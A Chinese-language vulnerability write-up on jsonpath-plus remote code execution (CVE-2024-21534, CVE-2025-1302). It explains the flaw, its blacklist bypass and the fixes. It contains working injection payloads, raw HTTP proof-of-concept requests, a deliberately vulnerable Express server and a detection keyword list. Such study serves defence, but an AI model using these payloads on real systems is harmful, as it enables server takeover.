---
id: web-nodejs-jsonpath-plus-expression-rce-constructor-blacklist-bypass
title: jsonpath-plus 表达式注入 RCE：用户可控 JSONPath 经 constructor.constructor 执行代码，数组键名绕过 constructor 黑名单（CVE-2024-21534/CVE-2025-1302）
type: scenario
domain: web
path: web/nodejs
technique: jsonpath-plus-jsonpath-expression-eval-rce
tags:
- nodejs
- jsonpath-plus
- jsonpath
- eval
- code-injection
- rce
- constructor
- function-constructor
- blacklist-bypass
- type-coercion
- npm
cve:
- CVE-2024-21534
- CVE-2025-1302
severity: critical
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
affected_versions: CVE-2024-21534：jsonpath-plus < 10.2.0；CVE-2025-1302：jsonpath-plus < 10.3.0（原文公告截图）；10.3.0 起修复
verification:
  verified_by: V1069
  verified_at: '2026-12-11T14:56:24+08:00'
  notes: 已对照原文及10张截图核对：公告标注CVE-2024-21534影响<10.2.0、CVE-2025-1302影响<10.3.0与affected_versions一致；10.0.0/10.2.0/10.3.0三端点复现输出与两条payload、两次修复diff（10.2.0引入BLOCKED_PROTO_PROPERTIES黑名单、10.3.0用String强制转字符串）均与原文一致；无来源/URL泄漏
url: /docs/web/nodejs/web-nodejs-jsonpath-plus-expression-rce-constructor-blacklist-bypass/
draft: false
kb_aliases:
- CVE-2024-21534
- CVE-2025-1302
- jsonpath-plus RCE
- JSONPath 表达式注入
- constructor.constructor RCE
- 数组键名绕过属性黑名单
---

## 一句话结论

当服务端把用户可控字符串作为 JSONPath 传给 jsonpath-plus（默认 `eval='safe'` 且未关闭脚本表达式）时，路径中的 `?(...)` 表达式会在 Node 进程内求值，攻击者用 `constructor.constructor(p)()` 沿原型链取到 Function 构造器执行任意 JS，再经 `process.mainModule.require('child_process')` 执行系统命令；即便目标升级到加了 constructor 黑名单的 10.2.0，仍可用数组键名 `''[['constructor']][['constructor']]` 在类型转换后取到 Function 完成绕过。

## 原理

- jsonpath-plus 是 JSONPath 的 JS 实现，支持在过滤表达式中写脚本（`$..[?(表达式)]`），该表达式会被交给内置的 SafeEval 按 JavaScript 语义求值。只要 `eval` 选项未被显式设为 `false`，默认的 `eval='safe'` 也会执行这些表达式。
- 求值环境没有对对象模型做隔离：任意字符串/数组/对象都能沿原型链访问 `constructor`。`''.constructor` 是 `String`，`''.constructor.constructor` 即 `Function`；`Function(p)` 把字符串 p 编译成函数，`Function(p)()` 立即执行。用 `this.process`（无接收者调用时 this 指向全局对象）或 `global.process` 可拿到 `process.mainModule.require('child_process').execSync(...)`，命令在服务端执行。
- CVE-2024-21534 的第一次修复在 SafeEval 读取成员表达式时引入黑名单 `BLOCKED_PROTO_PROPERTIES = {constructor, __proto__, __defineGetter__, __defineSetter__}`，并对 `!Object.hasOwn(obj, prop)` 的读取抛错。但属性名 `prop` 直接取自 AST 求值结果，**类型转换发生在检查之后**：`obj[['constructor']]` 中表达式求值得到的是数组本身，`Set.has(数组)` 与 `Object.hasOwn(obj, 数组)` 都不命中，随后 JS 属性访问才把数组隐式 `toString()` 成 `"constructor"` 去取属性，黑名单因此被绕过（CVE-2025-1302）。
- 10.3.0 的第二次修复先 `const prop = String(ast.computed ? SafeEval.evalAst(ast.property) : ast.property.name)` 强制转成字符串再做黑名单判断，并利用 `String(value)` 在 toString 返回非字符串时抛错的特性，封死类型转换绕过。
- 根因可归纳为：黑名单在 ToPropertyKey 强制转换之前比较，检查的值与实际用于属性访问的值不是同一个字符串。

## 触发条件

- 应用把外部可控输入（查询参数、POST body 中的 path 字段等）直接传给 `JSONPath({path, json})`，且未设置 `eval: false`；jsonpath-plus 为受影响版本（CVE-2024-21534 < 10.2.0，CVE-2025-1302 < 10.3.0）。
- 仅 json 数据可控、path 固定时不成立；需要 path 表达式本身来自攻击者。
- 目标为 Node.js 服务端（`process` 可用）；表达式在请求处理进程内执行，与响应是否回显无关，盲打亦可。
- 应用显式设置 `eval:false`、只允许受限 JSONPath 语法或已升级到 10.3.0 时，该链不成立。

## 利用步骤

1. 定位把用户输入作为 JSONPath 的接口，如 POST body `{"message": {...}, "path": "$.users[*].name"}` 直接传给 `JSONPath({path, json: message})`。
2. 对 < 10.2.0 版本提交带脚本表达式的路径，用 `constructor.constructor` 取 Function 执行代码：
   ```json
   {"message":{"a":1},"path":"$..[?(p=\"console.log(this.process.mainModule.require('child_process').execSync('whoami').toString())\"; constructor.constructor(p)())]"}
   ```
3. 对 10.2.0（已加 constructor 黑名单）改用数组键名绕过：用 `''[['constructor']][['constructor']]` 取到 Function，编译并执行同一段代码：
   ```json
   {"message":{"a":1},"path":"$..[?(p=\"console.log(this.process.mainModule.require('child_process').execSync('whoami').toString())\";a=''[['constructor']][['constructor']](p);a())]"}
   ```
4. 观察响应/服务端输出中的命令结果，或改用写文件、反弹 shell 等无回显外带方式。
5. 另一种等价写法（10.0.0 实测）：`$[?(var _$_root=[].constructor.constructor("console.log(this.process.mainModule.require('child_process').execSync('whoami').toString())");@root())]`。

## PoC

```http
POST /query HTTP/1.1
Host: target:3000
Content-Type: application/json

{"message":{"a":1},"path":"$..[?(p=\"console.log(this.process.mainModule.require('child_process').execSync('whoami').toString())\"; constructor.constructor(p)())]"}
```

```http
POST /query1 HTTP/1.1
Host: target:3000
Content-Type: application/json

{"message":{"a":1},"path":"$..[?(p=\"console.log(this.process.mainModule.require('child_process').execSync('whoami').toString())\";a=''[['constructor']][['constructor']](p);a())]"}
```

```javascript
// 最小复现服务端（隔离环境）：path 直接来自请求体
const express = require('express');
const { JSONPath } = require('jsonpath-plus');
express().use(express.json()).post('/query', (req, res) => {
  res.json({ result: JSONPath({ path: req.body.path, json: req.body.message }) });
}).listen(3000);
```

## 变体与关联

- 变体（黑名单绕过泛化）：任何"先比较原始属性名、后由 JS 做 ToPropertyKey 转换"的防护，都可用数组/对象键（`obj[['constructor']]`、`obj[{toString: () => 'constructor'}]`）让检查看到对象、访问看到字符串；检查必须在强制转字符串之后进行。
- 变体（取 Function 的其他链）：`[].constructor.constructor`、`''.constructor.constructor` 等等价，取决于表达式环境里可用字面量。
- 关联：[[web-nodejs-ssji-eval-function-command-execution]]（eval/Function 注入到 child_process 的通用出口）、[[web-nodejs-eval-math-constructor-allowlist-bypass]]（constructor 链绕过字符白名单的同类思路）。
- 边界：需要用户可控 path；仅数据可控时只能用普通 JSONPath 查询。`eval:false` 可关闭脚本表达式；不同版本补丁位置见 10.2.0/10.3.0 两次修复。

## 检测与防御

- 修复：升级 jsonpath-plus 到 10.3.0 及以上；不需要脚本表达式时显式 `eval:false`，从根上关闭求值。
- 加固：不要把用户输入当 JSONPath；必须支持时只允许受限语法（仅 `$ . [ ] * ?()` 数字下标与字段名的白名单解析），或改用不执行表达式的 JSONPath 实现。
- 检测：请求中出现 `constructor`、`__proto__`、`Function(`、`process.mainModule`、`execSync`、`child_process`、`[['constructor']]` 或 JSONPath 中的 `?(...;...)` 多语句表达式即高度可疑；结合 npm audit / SCA 告警与对 `JSONPath({path: req.` 的代码检索排查。
- 防御纵深：Node 进程降权、禁止出网与限制可执行命令无法阻止代码执行本身，只降低后果；WAF 对表达式变形不可靠。
